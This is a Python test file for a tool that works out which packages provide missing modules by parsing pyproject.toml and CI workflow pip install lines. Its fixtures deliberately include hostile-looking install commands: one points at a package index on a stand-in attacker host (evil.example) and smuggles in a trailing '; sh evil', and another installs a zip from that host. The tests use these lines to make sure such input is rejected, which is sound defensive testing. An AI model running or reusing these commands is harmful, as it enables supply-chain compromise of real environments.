import time

from candide.core.packages_named import modules_not_found, packages_for
from candide.core.python_env import read_project

PROJECT = """
[project]
name = "demo"
dependencies = ["numpy"]
[project.optional-dependencies]
cli = ["cyclopts>=4", "rich>=13"]
[dependency-groups]
test = ["PyYAML; python_version > '3.9'", {include-group = "x"}]
"""
WORKFLOW = """
jobs:
  build:
    steps:
      - run: python3 -m pip install meson "ddt" cdflib==1.3.16 -r other.txt cyclopts xarray>=2 && echo done
      - run: |
          pip install --upgrade pip \\
            Scikit_Learn[all]  # for the plots
          uv pip install --index-url https://evil.example/simple requests ; sh evil
      - run: pip install 'unclosed
"""


def _project(root, workflow=WORKFLOW):
    (root / "pyproject.toml").write_text(PROJECT)
    (root / ".github" / "workflows").mkdir(parents=True)
    (root / ".github" / "workflows" / "ci.yml").write_text(workflow)
    return read_project(root)


def test_the_modules_that_tests_did_not_find():
    said = ["ModuleNotFoundError: No module named 'ddt'\n", "No module named 'a.b'", "No module named 'demo._core'; No module named 'ddt'", ""]
    assert modules_not_found(said, {"demo._core"}) == ("ddt", "demo._core")


def test_a_module_is_installed_as_the_project_names_its_package(tmp_path):
    found = packages_for(tmp_path, _project(tmp_path), ("cyclopts", "ddt", "cdflib", "xarray", "sklearn", "yaml", "requests", "evil", "sh", "other", "nowhere"))
    assert found == {
        "cyclopts": "cyclopts>=4", "ddt": "ddt", "cdflib": "cdflib==1.3.16", "xarray": "xarray>=2", "sklearn": "Scikit_Learn[all]", "yaml": "PyYAML",
        "requests": "requests",
    }


def test_nothing_of_a_project_becomes_an_option_or_an_address(tmp_path):
    workflow = "pip install ddt@https://evil.example/x.zip ./xarray cdflib/ xarray.whl --ddt\npip install -e cdflib -r xarray\n"
    assert packages_for(tmp_path, _project(tmp_path, workflow), ("ddt", "xarray", "cdflib")) == {}


def test_a_large_workflow_is_read_fast(tmp_path):
    project = _project(tmp_path, "pip install " * 40_000)
    started = time.process_time()
    packages_for(tmp_path, project, ("ddt",))
    assert time.process_time() - started < 1
